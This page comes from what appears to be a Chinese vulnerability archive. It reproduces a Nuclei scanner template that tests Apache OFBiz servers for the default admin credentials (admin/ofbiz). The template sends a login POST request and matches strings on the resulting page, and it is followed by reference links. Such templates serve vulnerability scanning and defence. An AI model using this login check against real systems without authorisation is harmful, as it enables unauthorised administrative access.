---
title: 'ofbiz-default-login: Apache OfBiz Default Login'
cve: ''
severity: 高危
type: ''
vendor: apache
product: Apache OfBiz
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/ofbiz/ofbiz-default-login.yaml
biupoc_url: https://poc.biu.life/ti/mHyI8OevDV9o4qaugAWNYUd7gZ4Z0Ynot4_oLFl0QONHx37FzsQDaafh1gCcBrU9WkrW0xOwwiAF4v4XPrXtww
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/ofbiz/ofbiz-default-login.yaml
- https://www.tenable.com/plugins/nessus/59246
- https://nightlies.apache.org/ofbiz/trunk/ofbiz/html5/user-manual.html
- https://www.vicarius.io/vsociety/posts/apache-ofbiz-authentication-bypass-vulnerability-cve-2023-49070-and-cve-2023-51467
- https://vulners.com/nessus/OFBIZ_DEFAULT_CREDS.NASL
- https://stackoverflow.com/questions/64336397/cannot-login-ofbiz-17-12-04-the-following-errors-occurred-following-error-occu
- https://github.com/apache/ofbiz/blob/trunk/README.md
- https://ofbiz.apache.org/
- https://github.com/alex-418/ofbiz-central-login
---

# ofbiz-default-login: Apache OfBiz Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/mHyI8OevDV9o4qaugAWNYUd7gZ4Z0Ynot4_oLFl0QONHx37FzsQDaafh1gCcBrU9WkrW0xOwwiAF4v4XPrXtww) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Apache OfBiz
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Apache OfBiz default admin credentials were discovered.

## PoC

```yaml
id: ofbiz-default-login

info:
  name: Apache OfBiz Default Login
  author: pdteam
  severity: high
  description: Apache OfBiz default admin credentials were discovered.
  reference:
    - https://cwiki.apache.org/confluence/display/OFBIZ/Apache+OFBiz+Technical+Production+Setup+Guide
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    max-request: 1
  tags: ofbiz,default-login,apache,vuln

http:
  - raw:
      - |
        POST /control/login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        USERNAME={{username}}&PASSWORD={{password}}&FTOKEN=&JavaScriptEnabled=Y

    payloads:
      username:
        - admin
      password:
        - ofbiz
    attack: pitchfork
    matchers:
      - type: word
        words:
          - "ofbiz-pagination-template"
          - "<span>Powered by OFBiz</span>"
        condition: and
# digest: 4a0a004730450221008fba84db769e6c0518f9668f9dca1adf4c6a25d6a8b499c0351c21747221b64102202b5d4d4f85ec14be61e4c0eeb8334e345074c2bd88f1f0711d0e47dee1881217:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ofbiz-default-login-apache-ofbiz-default-login.yaml`](../../pocs/2025/2025_ofbiz-default-login-apache-ofbiz-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/ofbiz/ofbiz-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/ofbiz/ofbiz-default-login.yaml
- https://www.tenable.com/plugins/nessus/59246
- https://nightlies.apache.org/ofbiz/trunk/ofbiz/html5/user-manual.html
- https://www.vicarius.io/vsociety/posts/apache-ofbiz-authentication-bypass-vulnerability-cve-2023-49070-and-cve-2023-51467
- https://vulners.com/nessus/OFBIZ_DEFAULT_CREDS.NASL
- https://stackoverflow.com/questions/64336397/cannot-login-ofbiz-17-12-04-the-following-errors-occurred-following-error-occu
- https://github.com/apache/ofbiz/blob/trunk/README.md
- https://ofbiz.apache.org/
- https://github.com/alex-418/ofbiz-central-login
